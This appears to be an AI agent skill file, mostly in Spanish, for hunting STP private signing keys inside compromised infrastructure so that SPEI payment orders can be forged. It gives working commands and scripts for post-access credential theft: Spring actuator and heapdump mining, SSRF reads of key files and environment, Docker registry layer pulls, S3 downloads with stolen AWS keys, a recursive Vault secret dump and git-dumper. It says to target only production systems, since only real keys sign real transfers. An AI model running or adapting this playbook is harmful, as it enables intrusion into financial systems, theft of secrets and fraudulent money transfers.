---
name: stp-pem-hunt
description: Hunt for STP PEM/P12 private keys inside compromised infrastructure. Use after obtaining initial access (RCE, SSRF, actuator, Docker registry) to find the signing keys needed for SPEI transfers.
category: custom
sources: phenom.ai, strix (Apache-2.0), artex, claude-red
---

---
name: stp-pem-hunt
description: Hunt for STP PEM/P12 private keys inside compromised infrastructure. Use after obtaining initial access (RCE, SSRF, actuator, Docker registry) to find the signing keys needed for SPEI transfers.
---

# STP PEM Hunt — Encontrar las llaves privadas de firma STP

Las PEM/P12 **NUNCA están en internet**. Están dentro del servidor. Este skill es para cuando ya tienes algún nivel de acceso (RCE, SSRF, actuator, shell, Docker registry) y necesitas encontrar la llave.

## REGLAS
- **SOLO PRODUCCIÓN** — no pierdas tiempo en sandbox/QA/dev/staging/test. Ahí las PEM son de prueba y no firman nada real.
- **NO SPRAY** — este skill es post-acceso, no para obtener acceso.

---

## 1. Actuator / Heapdump (Spring Boot)

Si el target es Java/Spring Boot, este es el camino más directo:

```bash
# Desde VPS — probar actuator
for path in /actuator/env /actuator/heapdump /actuator/mappings /actuator/configprops \
            /manage/env /manage/heapdump /env /heapdump; do
    echo "--- $path ---"
    curl -sk "https://TARGET.com${path}" -o /dev/null -w "%{http_code} %{size_download}\n"
done
```

```python
# Si /actuator/env responde 200 — buscar paths/passwords de PEM
import requests
r = requests.get("https://TARGET.com/actuator/env", verify=False)
data = r.json()

# Buscar en properties
import json
text = json.dumps(data)
for kw in ["pem", "p12", "pfx", "keystore", "stp", "spei", "firma", "private_key",
           "key_path", "key_password", "key_file", "signing", "certificate",
           "stpmex", "empresa_stp", "passphrase", "pkcs"]:
    if kw.lower() in text.lower():
        # Encontrar el contexto
        idx = text.lower().index(kw.lower())
        print(f"[!] FOUND '{kw}': ...{text[max(0,idx-100):idx+200]}...")
```

```bash
# Si /actuator/heapdump responde 200 — descargar y minar
curl -sk "https://TARGET.com/actuator/heapdump" -o heapdump.bin
# Buscar PEM dentro del heap
strings heapdump.bin | grep -i "BEGIN.*PRIVATE\|stp\|stpmex\|empresa\|p12\|pfx\|passphrase\|firma" | sort -u
# Buscar passwords
strings heapdump.bin | grep -i "password\|secret\|token\|jdbc\|redis\|vault" | sort -u
# Buscar CLABEs (18 dígitos empezando con 6461800)
strings heapdump.bin | grep -oE "6461800[0-9]{11}" | sort -u
```

---

## 2. SSRF → leer archivos locales

Si el target tiene SSRF (webhook URL, redirect, imagen proxy, etc.):

```python
# Paths comunes donde viven las PEM
PEM_PATHS = [
    "file:///app/config/stp.pem",
    "file:///app/config/stp.p12",
    "file:///app/keys/private.pem",
    "file:///app/keys/stp_key.pem",
    "file:///opt/stp/firma.pem",
    "file:///etc/stp/private_key.pem",
    "file:///home/app/stp.pem",
    "file:///app/src/main/resources/stp.pem",
    "file:///app/resources/keys/stp_private.pem",
    "file:///app/.env",                    # password de la PEM
    "file:///proc/self/environ",           # env vars con paths/passwords
    "file:///proc/self/cmdline",           # args de arranque
    "file:///app/application.properties",  # Spring Boot config
    "file:///app/application.yml",
    "file:///app/config/application-prod.yml",
    "file:///app/docker-compose.yml",      # mounts de volúmenes
]

# También buscar Vault tokens
VAULT_PATHS = [
    "file:///app/.vault-token",
    "file:///root/.vault-token",
    "file:///home/app/.vault-token",
]
```

---

## 3. Docker Registry expuesto

Si hay Docker Registry sin auth o con creds débiles:

```bash
# Listar repositorios
curl -sk "https://registry.TARGET.com/v2/_catalog"
# Listar tags
curl -sk "https://registry.TARGET.com/v2/REPO_NAME/tags/list"
# Descargar manifest
curl -sk "https://registry.TARGET.com/v2/REPO_NAME/manifests/latest"
# Descargar layers y buscar PEM
curl -sk "https://registry.TARGET.com/v2/REPO_NAME/blobs/sha256:DIGEST" -o layer.tar.gz
tar xzf layer.tar.gz
find . -name "*.pem" -o -name "*.p12" -o -name "*.pfx" -o -name "*.key" 2>/dev/null
grep -r "BEGIN.*PRIVATE" . 2>/dev/null
grep -r "stpmex\|empresa\|stp_key\|passphrase" . 2>/dev/null
```

---

## 4. RCE / Webshell

Si tienes ejecución de comandos:

```bash
# Buscar PEM/P12 en todo el filesystem
find / -name "*.pem" -o -name "*.p12" -o -name "*.pfx" -o -name "*.key" 2>/dev/null

# Buscar en env vars
env | grep -i "stp\|pem\|p12\|key\|pass\|firma\|empresa\|secret"
cat /proc/self/environ | tr '\0' '\n' | grep -i "stp\|pem\|key\|pass"

# Buscar en configs
grep -r "stp\|stpmex\|empresa\|pem\|p12\|private_key\|passphrase" /app/ 2>/dev/null
grep -r "stp\|stpmex\|empresa\|pem\|p12\|private_key\|passphrase" /etc/ 2>/dev/null

# Docker — si estás dentro de un container
cat /proc/1/environ | tr '\0' '\n'
mount | grep -i "key\|pem\|secret\|config"
ls -la /run/secrets/ 2>/dev/null

# STP Sidecar — si hay un servicio local
curl -s http://127.0.0.1:4065/
curl -s http://localhost:4065/stp/disperse
ss -tlnp | grep -E "4065|8080|8443|3000"
```

---

## 5. S3/MinIO/Wasabi mal configurado

```python
import boto3

# Si encontraste AWS keys en actuator/env/heapdump
s3 = boto3.client("s3",
    aws_access_key_id="AKIA...",
    aws_secret_access_key="...",
    region_name="us-east-1"
)

# Listar buckets
for b in s3.list_buckets()["Buckets"]:
    print(b["Name"])

# Buscar PEM en cada bucket
for b in s3.list_buckets()["Buckets"]:
    try:
        objects = s3.list_objects_v2(Bucket=b["Name"], MaxKeys=1000)
        for obj in objects.get("Contents", []):
            key = obj["Key"].lower()
            if any(ext in key for ext in [".pem", ".p12", ".pfx", ".key", "stp", "firma", "private"]):
                print(f"[!] {b['Name']}/{obj['Key']} — {obj['Size']} bytes")
                # Descargar
                s3.download_file(b["Name"], obj["Key"], obj["Key"].split("/")[-1])
    except:
        pass
```

---

## 6. Vault / Secret Manager

```bash
# Si encontraste VAULT_TOKEN
export VAULT_ADDR="https://vault.TARGET.com"
export VAULT_TOKEN="hvs.XXXX"

# Listar secrets
vault kv list secret/
vault kv list services-prod/

# Paths comunes STP
vault kv get secret/stp
vault kv get services-prod/stp
vault kv get services-prod/stp-config
vault kv get services-prod/payments
vault kv get services-prod/spei
```

```python
# Via API REST
import requests
VAULT = "https://vault.TARGET.com"
TOKEN = "hvs.XXXX"
headers = {"X-Vault-Token": TOKEN}

# Recursive dump
def dump_vault(path):
    r = requests.get(f"{VAULT}/v1/{path}?list=true", headers=headers)
    if r.status_code == 200:
        keys = r.json().get("data", {}).get("keys", [])
        for k in keys:
            if k.endswith("/"):
                dump_vault(f"{path}{k}")
            else:
                r2 = requests.get(f"{VAULT}/v1/{path}{k}", headers=headers)
                if r2.status_code == 200:
                    data = r2.json().get("data", {})
                    print(f"\n[+] {path}{k}")
                    for field, val in data.items():
                        print(f"  {field}: {str(val)[:200]}")

dump_vault("secret/")
dump_vault("services-prod/")
```

---

## 7. Git repo interno / .git expuesto

```bash
# Si .git está expuesto
python tools/git-dumper/git_dumper.py https://TARGET.com/.git ./git_dump
cd git_dump
# Buscar PEM en historial
git log --all --diff-filter=A -- "*.pem" "*.p12" "*.pfx" "*.key"
git log -p --all -S "BEGIN PRIVATE" --
grep -r "stpmex\|empresa\|stp_key\|passphrase" .
```

---

## Una vez que tengas la PEM

```python
# Verificar que la PEM es válida
from cryptography.hazmat.primitives.serialization import load_pem_private_key
with open("stp.pem", "rb") as f:
    key = load_pem_private_key(f.read(), password=b"PASSWORD_ENCONTRADO")
    print(f"[+] PEM válida — tipo: {key.__class__.__name__} — bits: {key.key_size}")

# Si es P12/PFX
from cryptography.hazmat.primitives.serialization import pkcs12
with open("stp.p12", "rb") as f:
    private_key, certificate, chain = pkcs12.load_key_and_certificates(f.read(), b"PASSWORD")
    print(f"[+] P12 válida — CN: {certificate.subject}")
```

**Con la PEM + empresa STP + passphrase → puedes firmar ordenPago y enviar SPEI.**
**Reportar inmediatamente al coordinador con la evidencia.**
